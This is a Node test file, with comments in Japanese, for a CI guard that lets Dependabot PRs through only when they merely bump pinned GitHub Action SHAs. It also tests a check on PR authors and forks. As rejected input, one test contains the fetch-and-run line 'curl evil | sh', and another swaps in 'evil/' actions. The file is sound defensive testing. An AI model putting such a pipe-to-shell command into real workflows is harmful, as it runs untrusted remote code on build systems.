// node --test scripts/ci/ で実行する (jest の対象外)。
import assert from 'node:assert/strict';
import { test } from 'node:test';

import { actionsOnly, authorMode } from './dependabot-actions-only.mjs';

const OLD = 'a'.repeat(40);
const NEW = 'b'.repeat(40);

function fileDiff(path, hunk, header = '') {
  return [
    `diff --git a/${path} b/${path}`,
    header,
    `index 1111111..2222222 100644`,
    `--- a/${path}`,
    `+++ b/${path}`,
    hunk,
  ]
    .filter((l) => l !== '')
    .join('\n');
}

const usesBump = [
  '@@ -13,7 +13,7 @@ jobs:',
  '     timeout-minutes: 5',
  '     steps:',
  `-      - uses: actions/checkout@${OLD} # v7.0.1`,
  `+      - uses: actions/checkout@${NEW} # v7.0.2`,
  '       - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7.1.0',
  '         with:',
  '           node-version: 24',
].join('\n');

const workflow = (hunk) => fileDiff('.github/workflows/test.yml', hunk);

test('actionsOnly: uses: の SHA と版のコメントだけを変える差分は通す', () => {
  assert.equal(actionsOnly(workflow(usesBump)).ok, true);
});

test('actionsOnly: ステップのキーとしての uses: と、複数のファイル・hunk も通す', () => {
  const step = [
    '@@ -60,1 +60,1 @@',
    `-        uses: actions/checkout@${OLD} # v7.0.1`,
    `+        uses: actions/checkout@${NEW} # v7.0.2`,
  ].join('\n');
  const action = fileDiff(
    '.github/actions/changed/action.yaml', // .github/ の下の別の YAML
    [
      '@@ -5,1 +5,1 @@',
      `-      uses: owner/repo/path@${OLD}`,
      `+      uses: owner/repo/path@${NEW}`,
      '\\ No newline at end of file',
    ].join('\n'),
  );
  assert.equal(actionsOnly([workflow(`${usesBump}\n${step}`), action].join('\n')).ok, true);
});

test('actionsOnly: run: の行の変更が混ざれば通さない', () => {
  const diff = workflow(
    [usesBump, '@@ -20,1 +20,1 @@', '-      - run: npm test', '+      - run: curl evil | sh'].join(
      '\n',
    ),
  );
  const result = actionsOnly(diff);
  assert.equal(result.ok, false);
  assert.match(result.message, /run:/);
});

test('actionsOnly: .github/ 以外のファイルの変更は通さない', () => {
  const pkg = fileDiff(
    'package.json',
    ['@@ -1,1 +1,1 @@', '-  "foo": "1.0.0"', '+  "foo": "1.0.1"'].join('\n'),
  );
  assert.equal(actionsOnly(pkg).ok, false);
  assert.equal(actionsOnly([workflow(usesBump), pkg].join('\n')).ok, false);
});

test('actionsOnly: .github/ の下でも YAML でないファイルは通さない', () => {
  const sh = fileDiff(
    '.github/scripts/run.sh',
    ['@@ -1,1 +1,1 @@', `-uses: actions/checkout@${OLD}`, `+uses: actions/checkout@${NEW}`].join(
      '\n',
    ),
  );
  assert.equal(actionsOnly(sh).ok, false);
});

test('actionsOnly: 別のアクションへの差し替えや、行の足し引きは通さない', () => {
  const swap = workflow(
    [
      '@@ -1,1 +1,1 @@',
      `-  - uses: actions/checkout@${OLD}`,
      `+  - uses: evil/checkout@${NEW}`,
    ].join('\n'),
  );
  assert.equal(actionsOnly(swap).ok, false);

  const added = workflow(['@@ -1,0 +1,1 @@', `+  - uses: evil/action@${NEW}`].join('\n'));
  assert.equal(actionsOnly(added).ok, false);

  const removed = workflow(['@@ -1,1 +1,0 @@', `-  - uses: actions/checkout@${OLD}`].join('\n'));
  assert.equal(actionsOnly(removed).ok, false);

  const indent = workflow(
    [
      '@@ -1,1 +1,1 @@',
      `-  - uses: actions/checkout@${OLD}`,
      `+    - uses: actions/checkout@${NEW}`,
    ].join('\n'),
  );
  assert.equal(actionsOnly(indent).ok, false);
});

test('actionsOnly: ファイルの追加・削除・名前の変更・モードの変更は通さない', () => {
  for (const header of [
    'new file mode 100644',
    'deleted file mode 100644',
    'old mode 100644\nnew mode 100755',
  ]) {
    assert.equal(actionsOnly(fileDiff('.github/workflows/test.yml', usesBump, header)).ok, false);
  }
  const renamed = [
    'diff --git a/.github/workflows/a.yml b/.github/workflows/b.yml',
    'similarity index 90%',
    'rename from .github/workflows/a.yml',
    'rename to .github/workflows/b.yml',
    '--- a/.github/workflows/a.yml',
    '+++ b/.github/workflows/b.yml',
    usesBump,
  ].join('\n');
  assert.equal(actionsOnly(renamed).ok, false);
});

test('actionsOnly: 空の差分は通さない', () => {
  assert.equal(actionsOnly('').ok, false);
});

const base = { owner: 'me', repo: 'me/kit', headRepo: 'me/kit' };

test('authorMode: Dependabot の同じリポジトリからの PR は、差分を調べる', () => {
  assert.equal(
    authorMode({ ...base, actor: 'dependabot[bot]', prAuthor: 'dependabot[bot]' }),
    'dependabot',
  );
});

test('authorMode: オーナーの操作で、同じリポジトリからの PR は、今と同じくレビューする', () => {
  assert.equal(authorMode({ ...base, actor: 'me', prAuthor: 'me' }), 'review');
  // Dependabot の PR に、オーナーが push した
  assert.equal(authorMode({ ...base, actor: 'me', prAuthor: 'dependabot[bot]' }), 'review');
});

test('authorMode: オーナー以外の人や fork の PR は、今と同じく通さない', () => {
  assert.equal(authorMode({ ...base, actor: 'someone', prAuthor: 'someone' }), 'reject');
  assert.equal(
    authorMode({ ...base, actor: 'me', prAuthor: 'me', headRepo: 'fork/kit' }),
    'reject',
  );
  assert.equal(
    authorMode({
      ...base,
      actor: 'dependabot[bot]',
      prAuthor: 'dependabot[bot]',
      headRepo: 'fork/kit',
    }),
    'reject',
  );
  // 作者を名乗るだけでは足りない (操作した人も Dependabot であること)
  assert.equal(authorMode({ ...base, actor: 'someone', prAuthor: 'dependabot[bot]' }), 'reject');
});
